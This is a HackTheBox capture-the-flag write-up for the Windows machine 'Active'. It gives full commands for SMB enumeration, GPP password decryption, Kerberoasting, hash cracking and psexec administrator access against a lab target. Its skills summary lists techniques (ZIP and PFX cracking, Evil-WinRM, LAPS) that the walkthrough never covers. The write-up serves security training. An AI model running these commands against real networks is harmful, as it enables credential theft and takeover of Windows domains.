---
title: "Active HackTheBox Writeup: SMB Enumeration and Credential Attacks"
description: >-
  Active HackTheBox Easy Windows machine writeup covering SMB Enumeration,
  Cracking ZIP Password Protected File (fcrackzip), Cracking and reading .PFX
  File (crackpkcs12), Gaining SSL access with Evil-Wi
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - windows
  - easy
  - active
  - smb-enumeration
  - cracking-zip-password-protected-file-fcrackzip
  - cracking-and-reading-pfx-file-crackpkcs12
  - gaining-ssl-access-with-evil-winrm
  - penetration-testing
  - privilege-escalation
---

# Active

{% embed url="https://app.hackthebox.com/machines/148" %}

{% hint style="warning" %}
**Skills**:

* SMB Enumeration
* Cracking ZIP Password Protected File (fcrackzip)
* Cracking and reading .PFX File (crackpkcs12)
* Gaining SSL access with Evil-WinRM
* Information Leakage - Reading the user's Powershell history (User Pivoting)
* Abusing LAPS to get passwords (Get-LAPSPasswords.ps1) (Privilege Escalation)
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (2089).png" alt=""><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (2090).png" alt=""><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**/ Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.10.10.100 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2091).png" alt=""><figcaption></figcaption></figure>

**Analysis of open ports with extractport:**/ Using the extractport function to in a concise format display open ports and copy them to the clipboard.

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (2092).png" alt=""><figcaption></figcaption></figure></div>

**Port Version Scan with Nmap :**/ Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p53,88,135,139,389,445,464,593,636,3268,3269,5722,9389,47001,49152,49153,49154,49155,49157,49158,49165,49168,49173 10.10.10.100 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2093).png" alt=""><figcaption></figcaption></figure>

## **Enumeration et Exploitation :**

### **Enumeration SMB:**

Use crackmapexec to list systems and find the domain name.

```bash
crackmapexec smb 10.10.10.100
```

<figure><img src="../../../.gitbook/assets/image (1643).png" alt=""><figcaption></figcaption></figure>

#### **Time adjustment with NTP:**

Adjust the target machine time to avoid problems

```bash
ntpdate 10.10.10.100
```

<figure><img src="../../../.gitbook/assets/image (2099).png" alt=""><figcaption></figcaption></figure>

#### Configuration /etc/hosts:

Added Domain Controller to hosts file to allow ping:

<figure><img src="../../../.gitbook/assets/image (1644).png" alt=""><figcaption></figcaption></figure>

### **Listing Shared Resources**

Use smbclient or smbmap to explore shared resources on the network.

```bash
smbclient -L 10.10.10.100 -N
```

<figure><img src="../../../.gitbook/assets/image (1645).png" alt=""><figcaption></figcaption></figure>

```bash
smbmap -H 10.10.10.100
```

<figure><img src="../../../.gitbook/assets/image (1646).png" alt=""><figcaption></figcaption></figure>

### **Search for Specific Files**:

Explore directories looking for relevant files

```bash
smbmap -H 10.10.10.100 -r Replication
```

<figure><img src="../../../.gitbook/assets/image (1647).png" alt=""><figcaption></figcaption></figure>

```bash
smbmap -H 10.10.10.100 -r Replication/active.htb
```

<figure><img src="../../../.gitbook/assets/image (1648).png" alt=""><figcaption></figcaption></figure>

The `groups.xml` file is identified which may contain confidential information.

```bash
smbmap -H 10.10.10.100 --download Replication/active.htb/Policies/{31B2F340-016D-11D2-945F-00C04FB984F9}/MACHINE/Preferences/Groups/Groups.xml
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1649).png" alt=""><figcaption></figcaption></figure></div>

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1650).png" alt=""><figcaption></figcaption></figure></div>

### **Password decryption:**

Use `gpp-decrypt` to decrypt stored passwords.

```bash
gpp-decrypt 'edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ'
```

<figure><img src="../../../.gitbook/assets/image (1651).png" alt=""><figcaption></figcaption></figure>

### **Identifier validation:**

Use crackmapexec to check if IDs are valid

```bash
crackmapexec smb 10.10.10.100 -u 'SVC_TGS' -p 'GPPstillStandingStrong2k18'
```

<figure><img src="../../../.gitbook/assets/image (1652).png" alt=""><figcaption></figcaption></figure>

### **Exploration of Permissions:**

Use crackmapexec and smbmap to explore permissions on network sharing.

```bash
crackmapexec smb 10.10.10.100 -u 'SVC_TGS' -p 'GPPstillStandingStrong2k18' --shares
```

<figure><img src="../../../.gitbook/assets/image (1654).png" alt=""><figcaption></figcaption></figure>

### user.txt Flag Obtained:

```bash
smbmap -H 10.10.10.100 -u 'SVC_TGS' -p 'GPPstillStandingStrong2k18' -r Users
```

<figure><img src="../../../.gitbook/assets/image (1656).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1657).png" alt=""><figcaption></figcaption></figure>

### **Login to the Domain Controller:**

Using rpcclient to connect to the Domain Controller and explore users and groups:

```bash
rpcclient -U "SVC_TGS%GPPstillStandingStrong2k18" 10.10.10.100
```

<figure><img src="../../../.gitbook/assets/image (2095).png" alt=""><figcaption></figcaption></figure>

#### - To identify the admin group members:

```bash
rpcclient -U "SVC_TGS%GPPstillStandingStrong2k18" 10.10.10.100 -c 'querygroupmem 0x200'
```

#### - To get users in a specific group:

```bash
rpcclient -U "SVC_TGS%GPPstillStandingStrong2k18" 10.10.10.100 -c 'queryuser 0x1f4'
```

<figure><img src="../../../.gitbook/assets/image (2096).png" alt=""><figcaption></figcaption></figure>

#### - To list the descriptions of all users:

```bash
rpcclient -U "SVC_TGS%GPPstillStandingStrong2k18" 10.10.10.100 -c 'querydispinfo'
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (2097).png" alt=""><figcaption></figcaption></figure></div>

## Vulnerability [Kerberoast](https://book.hacktricks.xyz/windows-hardening/active-directory-methodology/kerberoast):

Kerberoast vulnerability is successfully exploited through the following command:

```bash
GetUserSPNs.py active.htb/SVC_TGS:GPPstillStandingStrong2k18
```

This command recovers a Grant-Ticketing Service (TGS) service ticket that exploits the vulnerability.

Then, to get an administrator hash, the -request parameter is added to the command:

```bash
GetUserSPNs.py active.htb/SVC_TGS:GPPstillStandingStrong2k18 -request
```

<figure><img src="../../../.gitbook/assets/image (2101).png" alt=""><figcaption></figcaption></figure>

## **Final Exploitation:**

### **Hash Cracking:**

Use John to try cracking the obtained hashes.

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

<figure><img src="../../../.gitbook/assets/image (2102).png" alt=""><figcaption></figcaption></figure>

### **Identifier validation:**

Use crackmapexec to validate the credentials obtained

```bash
crackmapexec smb 10.10.10.100 -u 'Administrator' -p 'Ticketmaster1968'
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (2103).png" alt=""><figcaption></figcaption></figure></div>

### **Psexec execution:**

Use psexec.py to obtain an interactive shell as administrator.

```bash
psexec.py active.htb/Administrator:Ticketmaster1968@10.10.10.100 cmd.exe
```

<figure><img src="../../../.gitbook/assets/image (2104).png" alt=""><figcaption></figcaption></figure>

### **Final Flag Obtained:**

Successfully getting the final flag once the administrator access is acquired.

<figure><img src="../../../.gitbook/assets/image (2105).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1410).png" alt="" width="563"><figcaption></figcaption></figure>
